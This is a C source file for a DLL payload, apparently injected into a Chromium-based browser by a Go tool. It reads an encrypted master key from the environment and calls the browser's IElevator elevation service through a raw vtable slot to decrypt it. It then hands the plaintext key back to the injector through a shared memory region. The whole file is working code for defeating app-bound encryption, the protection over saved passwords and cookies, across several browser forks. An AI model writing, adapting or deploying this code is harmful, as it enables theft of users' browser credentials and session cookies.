#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <oaidl.h>
#include <wincrypt.h>
#include <string.h>

#include "bootstrap.h"

#define ENV_ENC_B64 "HBD_ABE_ENC_B64"
#define ENV_ENC_MAX 8192

#define ENV_IDS     "HBD_ABE_IDS"
#define ENV_IDS_MAX 1024
#define MAX_IIDS    4

// AbeElevator is the elevation-service identity the Go browser table hands the
// payload via HBD_ABE_IDS: the class to create, the IElevator IIDs to try newest
// first, and the vtable slot of DecryptData. The payload no longer knows any browser.
typedef struct {
    GUID         clsid;
    GUID         iids[MAX_IIDS];
    unsigned int iidCount;
    unsigned int slot;
} AbeElevator;

typedef struct {
    HRESULT hr;      // last COM HRESULT (0 on success)
    DWORD   comErr;  // IElevator.DecryptData out DWORD (0 on success / non-COM paths)
    BYTE    errCode; // ABE_ERR_* (ABE_ERR_OK on success)
    BSTR    plain;   // 32-byte BSTR on success; NULL otherwise. Caller owns.
} extract_result;

static void DoExtractKey(BYTE *imageBase);
static extract_result extract_key_inner(void);
static void publish_key(BYTE *imageBase, const BYTE *plain);
static void publish_error(BYTE *imageBase, BYTE code, HRESULT hr, DWORD comErr);
static BOOL Base64DecodeStack(const char *b64, BYTE *out_buf, DWORD *out_len);
static BOOL ParseElevator(const BYTE *blob, DWORD len, AbeElevator *out);
static HRESULT CallDecryptDataBySlot(IUnknown *pObj, unsigned int vtblIndex,
                                      const BSTR bstrEnc, BSTR *pOut, DWORD *pErr);

BOOL WINAPI DllMain(HINSTANCE hInstance, DWORD dwReason, LPVOID lpReserved)
{
    if (dwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hInstance);
        if (lpReserved != NULL) {
            DoExtractKey((BYTE *)lpReserved);
        }
    }
    return TRUE;
}

// DoExtractKey is the orchestrator: it handles COM init/uninit, delegates the
// key-extraction work to extract_key_inner, and publishes either the master key
// or a structured error into the scratch region the Go injector reads.
static void DoExtractKey(BYTE *imageBase)
{
    HRESULT initHr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BOOL weInited = SUCCEEDED(initHr);

    extract_result r = extract_key_inner();

    if (r.errCode == ABE_ERR_OK && r.plain != NULL &&
        SysStringByteLen(r.plain) == BOOTSTRAP_KEY_LEN) {
        publish_key(imageBase, (const BYTE *)r.plain);
    } else if (r.errCode == ABE_ERR_OK && r.plain != NULL) {
        // COM call succeeded but returned wrong length.
        publish_error(imageBase, ABE_ERR_KEY_LEN, r.hr, 0);
    } else {
        publish_error(imageBase, r.errCode, r.hr, r.comErr);
    }

    if (r.plain) {
        SecureZeroMemory(r.plain, SysStringByteLen(r.plain));
        SysFreeString(r.plain);
    }

    if (weInited) {
        CoUninitialize();
    }
}

// extract_key_inner reads the elevator identity and the encrypted key from the
// environment, creates the elevator, and hands the plaintext BSTR to the caller.
static extract_result extract_key_inner(void)
{
    extract_result r = {0, 0, ABE_ERR_OK, NULL};

    char idsB64[ENV_IDS_MAX];
    DWORD idsLen = GetEnvironmentVariableA(ENV_IDS, idsB64, ENV_IDS_MAX);
    if (idsLen == 0 || idsLen >= ENV_IDS_MAX) {
        r.errCode = ABE_ERR_IDS_MISSING;
        return r;
    }
    BYTE idsBlob[ENV_IDS_MAX];
    DWORD idsBlobLen = ENV_IDS_MAX;
    AbeElevator elevator;
    if (!Base64DecodeStack(idsB64, idsBlob, &idsBlobLen) ||
        !ParseElevator(idsBlob, idsBlobLen, &elevator)) {
        r.errCode = ABE_ERR_IDS_PARSE;
        return r;
    }

    char envEnc[ENV_ENC_MAX];
    DWORD envEncLen = GetEnvironmentVariableA(ENV_ENC_B64, envEnc, ENV_ENC_MAX);
    if (envEncLen == 0 || envEncLen >= ENV_ENC_MAX) {
        r.errCode = ABE_ERR_ENV_MISSING;
        return r;
    }

    BYTE encKey[ENV_ENC_MAX];
    DWORD encKeyLen = ENV_ENC_MAX;
    if (!Base64DecodeStack(envEnc, encKey, &encKeyLen) || encKeyLen == 0) {
        SecureZeroMemory(encKey, ENV_ENC_MAX);
        SecureZeroMemory(envEnc, ENV_ENC_MAX);
        r.errCode = ABE_ERR_BASE64;
        return r;
    }

    BSTR bstrEnc = SysAllocStringByteLen((LPCSTR)encKey, encKeyLen);
    SecureZeroMemory(encKey, ENV_ENC_MAX);
    SecureZeroMemory(envEnc, ENV_ENC_MAX);
    if (!bstrEnc) {
        r.errCode = ABE_ERR_BSTR_ALLOC;
        return r;
    }

    // Browsers rotate their elevator interface across versions and deregister the
    // old IID; the IID list is ordered newest first, so the first that answers wins.
    IUnknown *pObj = NULL;
    HRESULT hr = E_FAIL;
    for (unsigned int i = 0; i < elevator.iidCount && !pObj; ++i) {
        hr = CoCreateInstance(&elevator.clsid, NULL, CLSCTX_LOCAL_SERVER,
                              &elevator.iids[i], (void **)&pObj);
        if (FAILED(hr)) pObj = NULL;
    }
    if (!pObj) {
        SysFreeString(bstrEnc);
        r.hr = hr;
        r.errCode = ABE_ERR_COM_CREATE;
        return r;
    }

    CoSetProxyBlanket(pObj,
                       RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                       COLE_DEFAULT_PRINCIPAL,
                       RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                       RPC_C_IMP_LEVEL_IMPERSONATE,
                       NULL, EOAC_DYNAMIC_CLOAKING);

    BSTR bstrPlain = NULL;
    DWORD comErr = 0;
    hr = CallDecryptDataBySlot(pObj, elevator.slot, bstrEnc, &bstrPlain, &comErr);
    pObj->lpVtbl->Release(pObj);
    SysFreeString(bstrEnc);

    if (FAILED(hr) || bstrPlain == NULL) {
        r.hr = hr;
        r.comErr = comErr;
        r.errCode = ABE_ERR_DECRYPT_DATA;
        return r;
    }

    r.hr = hr;
    r.comErr = comErr;
    r.errCode = ABE_ERR_OK;
    r.plain = bstrPlain;
    return r;
}

static void publish_key(BYTE *imageBase, const BYTE *plain)
{
    // Write key before status; Go reads key only after status == READY.
    for (UINT i = 0; i < BOOTSTRAP_KEY_LEN; ++i) {
        imageBase[BOOTSTRAP_KEY_OFFSET + i] = plain[i];
    }
    MemoryBarrier();
    imageBase[BOOTSTRAP_KEY_STATUS_OFFSET] = BOOTSTRAP_KEY_STATUS_READY;
}

static void publish_error(BYTE *imageBase, BYTE code, HRESULT hr, DWORD comErr)
{
    *(volatile BYTE  *)(imageBase + BOOTSTRAP_EXTRACT_ERR_CODE_OFFSET) = code;
    *(volatile DWORD *)(imageBase + BOOTSTRAP_HRESULT_OFFSET)          = (DWORD)hr;
    *(volatile DWORD *)(imageBase + BOOTSTRAP_COMERR_OFFSET)           = comErr;
}

static BOOL Base64DecodeStack(const char *b64, BYTE *out_buf, DWORD *out_len)
{
    DWORD flags = 0;
    DWORD skip = 0;
    return CryptStringToBinaryA(b64, 0, CRYPT_STRING_BASE64,
                                 out_buf, out_len, &skip, &flags);
}

// ParseElevator reads the HBD_ABE_IDS blob: slot, IID count, the CLSID, then one
// 16-byte GUID per IID. GUIDs are copied raw because Go lays them out in the same
// byte order a Windows GUID occupies in memory.
static BOOL ParseElevator(const BYTE *blob, DWORD len, AbeElevator *out)
{
    if (len < 2 + sizeof(GUID)) {
        return FALSE;
    }
    unsigned int slot = blob[0];
    unsigned int count = blob[1];
    if (count == 0 || count > MAX_IIDS) {
        return FALSE;
    }
    if (len != 2 + sizeof(GUID) + count * sizeof(GUID)) {
        return FALSE;
    }
    out->slot = slot;
    out->iidCount = count;
    memcpy(&out->clsid, blob + 2, sizeof(GUID));
    for (unsigned int i = 0; i < count; ++i) {
        memcpy(&out->iids[i], blob + 2 + sizeof(GUID) + i * sizeof(GUID), sizeof(GUID));
    }
    return TRUE;
}

// CallDecryptDataBySlot calls DecryptData through its vtable slot, so the payload
// need not declare each fork's full COM interface. The slot comes from the Go table.
static HRESULT CallDecryptDataBySlot(IUnknown *pObj, unsigned int vtblIndex,
                                      const BSTR bstrEnc, BSTR *pOut, DWORD *pErr)
{
    typedef HRESULT(STDMETHODCALLTYPE *DecryptDataFn)(
        void *This, const BSTR, BSTR *, DWORD *);

    if (!pObj || vtblIndex == 0) {
        return E_INVALIDARG;
    }
    void **vtbl = (void **)pObj->lpVtbl;
    DecryptDataFn fn = (DecryptDataFn)vtbl[vtblIndex];
    if (!fn) {
        return E_POINTER;
    }
    return fn(pObj, bstrEnc, pOut, pErr);
}
